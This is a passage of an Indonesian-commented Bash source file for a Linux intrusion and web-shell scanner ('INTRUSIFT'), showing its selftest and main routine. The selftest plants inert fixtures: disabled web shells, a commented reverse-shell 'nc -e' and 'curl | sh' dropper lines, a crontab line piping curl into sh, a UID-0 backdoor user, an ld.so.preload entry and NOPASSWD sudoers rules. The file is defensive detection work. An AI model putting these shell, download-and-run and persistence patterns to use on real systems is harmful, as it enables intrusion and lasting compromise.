  cat > "$t/web/shell_flat.php" <<'EOF'
<?php
/* FIXTURE UJI flatline — NON-FUNGSIONAL */
if (false) {
    $x = base64_decode($p);
    system($x);
}
EOF
  cat > "$t/web/corr_test.php" <<'EOF'
<?php
/* FIXTURE UJI korelasi — NON-FUNGSIONAL */
if (false) {
    $d = str_rot13($s);
    $t = $_GET['k'];
    run($d);
}
function run($c){ system($c); }
EOF
  cat > "$t/web/shell_node.js" <<'EOF'
// FIXTURE UJI Node — NON-FUNGSIONAL
if (false) { require('child_process').exec(req.query.cmd); }
EOF
  cat > "$t/web/page2.jsp" <<'EOF'
<%-- FIXTURE UJI spasi — NON-FUNGSIONAL --%>
<% if (false) { Runtime . getRuntime () . exec ( request.getParameter("cmd") ); } %>
EOF
  cat > "$t/web/page2.aspx" <<'EOF'
<%@ Page Language="C#" %>
<% if (false) { System.Diagnostics.Process.Start(Request["cmd"]); } %>
EOF
  cat > "$t/web/dropper.sh" <<'EOF'
#!/bin/sh
exit 0
# FIXTURE UJI — NON-FUNGSIONAL (komentar)
# curl -fsSL http://example.invalid/i | sh
# nc -e /bin/sh 10.0.0.1 4444
EOF
  cat > "$t/web/shell.cgi.py" <<'EOF'
import os, sys
if False:
    os.system(sys.argv[1])
EOF
  cat > "$t/web/dl.pl" <<'EOF'
#!/usr/bin/perl
if (0) { system(param('cmd')); }
EOF
  printf 'DB_PASSWORD=rahasia\n' > "$t/web/.env"
  printf 'php_value auto_prepend_file /tmp/x.php\n' > "$t/web/.htaccess"

  printf '17 * * * * root curl -fsSL http://example.invalid/e.sh | sh\n' > "$t/sys/etc/crontab"
  printf '@reboot root /usr/local/bin/watchdog.sh\n' >> "$t/sys/etc/crontab"
  printf '0 2 * * * root /usr/local/bin/backup.sh\n' > "$t/sys/etc/cron.d/backup"

  # --- Regression v1.0.1: komentar vs instruksi aktif ---
  # URL di KOMENTAR (replika FP man-db) -> TIDAK boleh dilaporkan
  cat > "$t/sys/etc/cron.d/urlcomment" <<'EOF'
# cron replika man-db: lihat https://bugs.debian.org/209185
# curl -fsSL https://example.invalid/x | sh
# Tanpa instruksi aktif di file ini.
EOF
  # URL telanjang pada BARIS AKTIF -> CRON_URL MEDIUM
  printf '30 3 * * * root /usr/local/bin/sync-portal https://example.invalid/feed\n' > "$t/sys/etc/cron.d/urlactive"
  # Skrip resmi Debian man-db (verbatim dari paket man-db 2.11.2-2) -> 0 temuan
  cat > "$t/sys/etc/cron.daily/man-db" <<'MANDB'
#!/bin/sh
#
# man-db cron daily

set -e

if [ -d /run/systemd/system ]; then
    # Skip in favour of systemd timer.
    exit 0
fi

# This should be set by cron, but apparently isn't always; see
# https://bugs.debian.org/209185.  Add fallbacks so that start-stop-daemon
# can be found.
export PATH="$PATH:/usr/local/sbin:/usr/sbin:/sbin"

iosched_idle=
# Don't try to change I/O priority in a vserver or OpenVZ.
if ! grep -Eq '(envID|VxID):.*[1-9]' /proc/self/status && \
   { [ ! -d /proc/vz ] || [ -d /proc/bc ]; }; then
    iosched_idle='--iosched idle'
fi

if ! [ -d /var/cache/man ]; then
    # Recover from deletion, per FHS.
    install -d -o man -g man -m 0755 /var/cache/man
fi

# expunge old catman pages which have not been read in a week
if [ -d /var/cache/man ]; then
  cd /
  # shellcheck disable=SC2086
  start-stop-daemon --start --pidfile /dev/null --startas /bin/sh \
	--oknodo --chuid man $iosched_idle -- -c \
	"find /var/cache/man -type f -name '*.gz' -atime +6 -print0 | \
	 xargs -r0 rm -f"
fi

# regenerate man database
if [ -x /usr/bin/mandb ]; then
    # --pidfile /dev/null so it always starts; mandb isn't really a daemon,
    # but we want to start it like one.
    # shellcheck disable=SC2086
    start-stop-daemon --start --pidfile /dev/null \
		      --startas /usr/bin/mandb --oknodo --chuid man \
		      $iosched_idle \
		      -- --no-purge --quiet
fi

exit 0
MANDB
  cat > "$t/sys/etc/cron.weekly/man-db" <<'MANDBW'
#!/bin/sh
#
# man-db cron weekly

set -e

if [ -d /run/systemd/system ]; then
    # Skip in favour of systemd timer.
    exit 0
fi

# This should be set by cron, but apparently isn't always; see
# https://bugs.debian.org/209185.  Add fallbacks so that start-stop-daemon
# can be found.
export PATH="$PATH:/usr/local/sbin:/usr/sbin:/sbin"

iosched_idle=
# Don't try to change I/O priority in a vserver or OpenVZ.
if ! grep -Eq '(envID|VxID):.*[1-9]' /proc/self/status && \
   { [ ! -d /proc/vz ] || [ -d /proc/bc ]; }; then
    iosched_idle='--iosched idle'
fi

if ! [ -d /var/cache/man ]; then
    # Recover from deletion, per FHS.
    install -d -o man -g man -m 0755 /var/cache/man
fi

# regenerate man database
if [ -x /usr/bin/mandb ]; then
    # --pidfile /dev/null so it always starts; mandb isn't really a daemon,
    # but we want to start it like one.
    # shellcheck disable=SC2086
    start-stop-daemon --start --pidfile /dev/null \
		      --startas /usr/bin/mandb --oknodo --chuid man \
		      $iosched_idle \
		      -- --quiet
fi

exit 0
MANDBW
  printf 'command="/dev/shm/.u" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAItest fixture\n' > "$t/sys/root/.ssh/authorized_keys"
  printf '[Service]\nExecStart=/dev/shm/.x\n' > "$t/sys/etc/systemd/system/sysupdate.service"
  printf '/dev/shm/libx.so\n' > "$t/sys/etc/ld.so.preload"
  printf 'root:x:0:0:root:/root:/bin/bash\nhacker:x:0:0:bd:/root:/bin/bash\n' > "$t/sys/etc/passwd"
  printf 'nobody ALL=(ALL) NOPASSWD:ALL\n' > "$t/sys/etc/sudoers.d/zz"
  # main sudoers: entri default distro %sudo (replika temuan Cloud Shell #2) -> LOW
  printf 'root ALL=(ALL:ALL) ALL\n%%sudo\tALL=NOPASSWD: ALL\n#includedir /etc/sudoers.d\n' > "$t/sys/etc/sudoers"
  # --- Regression v1.0.1: sudoers ---
  # hanya komentar -> TIDAK boleh ada temuan NOPASSWD
  printf '# NOPASSWD utk wheel sudah dicabut: # %%wheel ALL=NOPASSWD: ALL\n' > "$t/sys/etc/sudoers.d/commented"
  chmod 0440 "$t/sys/etc/sudoers.d/commented"
  # pola default distro -> LOW
  printf '%%sudo ALL=(ALL:ALL) NOPASSWD:ALL\n' > "$t/sys/etc/sudoers.d/default"
  chmod 0440 "$t/sys/etc/sudoers.d/default"
  # pengguna khusus + mode 0666 (bisa ditulis non-root) -> MEDIUM + HIGH perms
  printf 'backupops ALL=(root) NOPASSWD: /usr/bin/rsync\n' > "$t/sys/etc/sudoers.d/danger"
  chmod 0666 "$t/sys/etc/sudoers.d/danger"
  # mode 0644 -> SUDOERS_PERMS LOW ('bad permissions, should be mode 0440')
  printf 'Defaults env_keep += "SSH_AUTH_SOCK"\n' > "$t/sys/etc/sudoers.d/envs"
  chmod 0644 "$t/sys/etc/sudoers.d/envs"
  # #uid (spesifikasi user uid) BUKAN komentar -> harus dilaporkan
  printf '#0 ALL=(ALL) NOPASSWD: ALL\n' > "$t/sys/etc/sudoers.d/uidspec"
  chmod 0440 "$t/sys/etc/sudoers.d/uidspec"
  # --- Regression v1.0.1: sshd tertulis vs efektif ---
  printf 'PermitRootLogin yes\nPermitEmptyPasswords yes\n' > "$t/sys/etc/ssh/sshd_config.d/10-cloud.conf"
  cat > "$t/sys/etc/ssh/sshd_config" <<'EOF'
# Fixture sshd — PermitRootLogin di komentar TIDAK dilaporkan
# PermitRootLogin yes
Include /etc/ssh/sshd_config.d/*.conf
PermitRootLogin prohibit-password
PermitEmptyPasswords no
EOF
  printf '#!/bin/sh\nexit 0\n' > "$t/sys/dev/shm/.x"
  chmod 755 "$t/sys/dev/shm/.x"

  # konfigurasi scan mengarah ke fixture
  WEBROOTS=("$t/web"); SYSROOT="$t/sys"; OUTDIR="$t/out"
  WORKDIR="$t/out/.work"; ERRLOG="$WORKDIR/errors.log"
  FILES_LIST="$WORKDIR/files.list"; SUSALL="$WORKDIR/suspects.list"; ALLLIST="$WORKDIR/allfiles.list"
  OUT_TXT="$OUTDIR/report.txt"; OUT_JSON="$OUTDIR/report.json"
  OUT_CSV="$OUTDIR/report.csv"; OUT_HTML="$OUTDIR/report.html"
  NO_COLOR=1 QUIET=1 FILES_TOTAL=0 DOTCOUNT=0 RECENTCOUNT=0
  INTRUSIFT_SELFTEST=1   # fixture sysroot milik user uji — lewati temuan owner sudoers
  load_rules
  if ! verify_rule_registry; then
    errm "Selftest GAGAL: inventaris --list-rules tidak konsisten dengan kode"
    return 1
  fi
  log "selftest: menjalankan mesin deteksi atas fixture..."
  scan_root "$t/web" 0
  run_persistence

  # unit-test parser visudo: output bersih/'bad permissions' diabaikan,
  # syntax error & error semantik ditangkap (regression SUDOERS_SYNTAX
  # tanpa butuh visudo terpasang)
  local _before=$TOTAL_FINDINGS
  parse_visudo_output $'/etc/sudoers: parsed OK\n/etc/sudoers.d/envs: bad permissions, should be mode 0440' 0
  if (( TOTAL_FINDINGS != _before )); then
    errm "Selftest GAGAL: parse_visudo_output salah lapor utk output bersih/bad-permissions"
    return 1
  fi
  parse_visudo_output '>>> /etc/sudoers.d/broken: syntax error near line 3 <<<' 1
  if (( TOTAL_FINDINGS != _before + 1 )); then
    errm "Selftest GAGAL: parse_visudo_output tidak menangkap syntax error"
    return 1
  fi
  parse_visudo_output '/etc/sudoers.d/broken2:17: unknown defaults entry "xyz"' 1
  if (( TOTAL_FINDINGS != _before + 2 )); then
    errm "Selftest GAGAL: parse_visudo_output tidak menangkap error semantik visudo (exit!=0)"
    return 1
  fi

  write_txt; write_json; write_csv; write_html

  if ! command -v python3 >/dev/null 2>&1; then
    warn "python3 tidak ada — verifikasi JSON dilewati (laporan tetap dibuat)"
    ls -l "$OUTDIR" && return 0
  fi
  export ST_OUT="$OUTDIR"
  python3 - <<'PYEOF'
import json, os, sys
out = os.environ['ST_OUT']
d = json.load(open(os.path.join(out, 'report.json')))
rules = {f['rule'] for f in d['findings']}
required = ['EVAL_INPUT','PARAM_SHELLNAME','EVAL_GENERIC','CMD_INPUT','SYSTEM_STANDALONE',
            'WEBSHELL_NAMES','EVAL_DECODE_CHAIN','DECODE_CHAIN','B64_BLOB','DOUBLE_EXT',
            'HIDDEN_SCRIPT','UPLOAD_DIR_SCRIPT','UPLOAD_INPUT','PHP_IN_IMAGE','JSP_RUNTIME',
            'JSP_EXEC_PARAM','ASP_EVAL','PY_EXEC_INPUT','PL_SYS_INPUT','ENV_FILE',
            'HTACCESS_TAMPER','CRON_SUSPICIOUS','SSH_FORCED_CMD','SYSTEMD_SUSPICIOUS',
            'LD_PRELOAD','PASSWD_UID0','TMP_EXEC','SUDOERS_NOPASSWD',
            'BACKTICK_INPUT','BACKTICK_VAR','HEX_EVAL','MULTILINE_EXEC_INPUT',
            'MULTILINE_DECODE_EXEC','JS_EXEC_INPUT','JS_CHILDPROC','SHELL_DOWNPIPE',
            'SHELL_REVCONN','ASPX_PROC_REQ','CORR_FULL',
            # regression v1.0.1
            'CRON_URL','CRON_REBOOT','SSHD_ROOT_LOGIN','SSHD_ROOT_EFFECTIVE',
            'SSHD_DAEMON','SSHD_EMPTY_PASSWORDS','SUDOERS_PERMS','SUDOERS_SYNTAX']
missing = [r for r in required if r not in rules]
clean_bad = [f for f in d['findings'] if 'clean_index' in f['file'] and f['severity'] in ('CRITICAL','HIGH','MEDIUM')]
# fixture bersih: skrip man-db asli & file berisi URL di komentar TIDAK boleh dilaporkan
def hits(sub): return [f for f in d['findings'] if sub in f['file']]
clean_sys = ['cron.daily/man-db','cron.weekly/man-db','cron.d/urlcomment','sudoers.d/commented']
fp = {s: hits(s) for s in clean_sys}
csv_lines = sum(1 for _ in open(os.path.join(out,'report.csv'))) - 1
html = open(os.path.join(out,'report.html')).read()
txt = open(os.path.join(out,'report.txt')).read()
fails = []
if missing: fails.append('aturan tidak terdeteksi: %s' % missing)
if clean_bad: fails.append('file bersih terdeteksi: %s' % [f['rule'] for f in clean_bad])
for s, h in fp.items():
    if h: fails.append('fixture bersih dilaporkan: %s -> %s' % (s, sorted({f['rule'] for f in h})))
# hitungan regression v1.0.1
cnt = lambda r: sum(1 for f in d['findings'] if f['rule'] == r)
counts = {r: cnt(r) for r in ['CRON_SUSPICIOUS','CRON_URL','CRON_REBOOT','SSHD_ROOT_LOGIN',
                              'SSHD_EMPTY_PASSWORDS','SUDOERS_NOPASSWD','SUDOERS_PERMS']}
if counts['CRON_SUSPICIOUS'] != 1: fails.append('CRON_SUSPICIOUS=%d, harus 1 (hanya crontab curl|sh; komentar man-db tidak)' % counts['CRON_SUSPICIOUS'])
if counts['CRON_URL'] != 1: fails.append('CRON_URL=%d, harus 1 (URL pada baris aktif)' % counts['CRON_URL'])
if counts['CRON_REBOOT'] != 1: fails.append('CRON_REBOOT=%d, harus 1' % counts['CRON_REBOOT'])
if counts['SSHD_ROOT_LOGIN'] != 2: fails.append('SSHD_ROOT_LOGIN=%d, harus 2 (include yes + prohibit-password; komentar tidak terlapor)' % counts['SSHD_ROOT_LOGIN'])
if counts['SSHD_EMPTY_PASSWORDS'] != 1: fails.append('SSHD_EMPTY_PASSWORDS=%d, harus 1' % counts['SSHD_EMPTY_PASSWORDS'])
if counts['SUDOERS_NOPASSWD'] != 5: fails.append('SUDOERS_NOPASSWD=%d, harus 5 (sudoers %%sudo, zz, default, danger, uidspec; komentar tidak)' % counts['SUDOERS_NOPASSWD'])
if counts['SUDOERS_PERMS'] != 4: fails.append('SUDOERS_PERMS=%d, harus 4 (sudoers 644, zz 644, danger 666, envs 644)' % counts['SUDOERS_PERMS'])
if 'BATASAN PEMERIKSAAN' not in txt: fails.append('TXT tanpa bagian BATASAN PEMERIKSAAN')
if '<table' not in html or 'viewport' not in html: fails.append('HTML tidak lengkap')
if 'RINGKASAN' not in txt: fails.append('TXT tidak lengkap')
if csv_lines != d['summary']['total']: fails.append('CSV baris %d != total temuan %d' % (csv_lines, d['summary']['total']))
print('  JSON valid          : OK')
print('  total temuan        : %d (CRITICAL=%d HIGH=%d)' % (d['summary']['total'], d['summary']['CRITICAL'], d['summary']['HIGH']))
print('  file bersih         : %s' % ('BERSIH' if not clean_bad else 'DILAPOR SALAH'))
print('  FP man-db/komentar  : %s' % ('TIDAK ADA' if not any(fp.values()) else 'GAGAL: %s' % list(fp)))
print('  hitungan regression : %s' % counts)
if fails:
    print('SELFTEST GAGAL:'); [print('  -', x) for x in fails]; sys.exit(1)
print('SELFTEST LULUS')
PYEOF
  local rc=$?
  if (( rc == 0 )); then okm "Selftest lulus — mesin deteksi & keempat penulis output bekerja"; else errm "Selftest GAGAL"; fi
  return $rc
}

# ----------------------------------------------------------------------------
# Main
# ----------------------------------------------------------------------------
main() {
  parse_args "$@"
  load_rules
  if (( SELFTEST )); then selftest; exit $?; fi

  mkdir -p "$OUTDIR/.work" || { errm "Tidak bisa membuat $OUTDIR"; exit 2; }
  WORKDIR="$OUTDIR/.work"
  ERRLOG="$WORKDIR/errors.log"; FILES_LIST="$WORKDIR/files.list"; SUSALL="$WORKDIR/suspects.list"; ALLLIST="$WORKDIR/allfiles.list"
  OUT_TXT="$OUTDIR/report.txt"; OUT_JSON="$OUTDIR/report.json"
  OUT_CSV="$OUTDIR/report.csv"; OUT_HTML="$OUTDIR/report.html"
  FILES_TOTAL=0

  log "${C_B}INTRUSIFT v${VERSION} — Linux Threat Detection & Digital Forensics Scanner${C_0}"
  log "${C_DIM}webroot: ${WEBROOTS[*]} | sysroot: $SYSROOT${C_0}"

  local idx=0 root
  for root in "${WEBROOTS[@]}"; do
    scan_root "$root" "$idx"
    idx=$((idx + 1))
  done

  if (( DO_PERSIST )); then
    run_persistence
  else
    log "${C_DIM}persistence check dilewati (--no-persistence/--fast)${C_0}"
  fi

  # catatan permission denied
  if [[ -s "$ERRLOG" ]]; then
    local nd
    nd=$(grep -ci 'permission denied' "$ERRLOG" 2>/dev/null || true)
    (( nd > 0 )) && add_finding INFO sistem "stderr" 0 PERM_DENIED "$nd lokasi ditolak akses" \
      "Beberapa berkas/direktori tidak terbaca — jalankan ulang sebagai root untuk hasil lengkap."
  fi

  write_txt; write_json; write_csv; write_html

  log ""
  hdr "Ringkasan"
  log "  ${C_RED}CRITICAL : $N_CRIT${C_0}"
  log "  HIGH     : $N_HIGH"
  log "  ${C_YEL}MEDIUM   : $N_MED${C_0}"
  log "  LOW      : $N_LOW"
  log "  INFO     : $N_INFO"
  log "  ${C_B}total    : $TOTAL_FINDINGS${C_0} (file kandidat: $FILES_TOTAL)"
  (( CAPPED )) && warn "batas temuan tercapai ($MAX_FINDINGS) — hasil dipangkas"
  log ""
  okm "Laporan tersimpan di: $OUTDIR"
  log "  report.txt  report.json  report.csv  report.html"

  (( N_CRIT + N_HIGH > 0 )) && exit 1
  exit 0
}

main "$@"
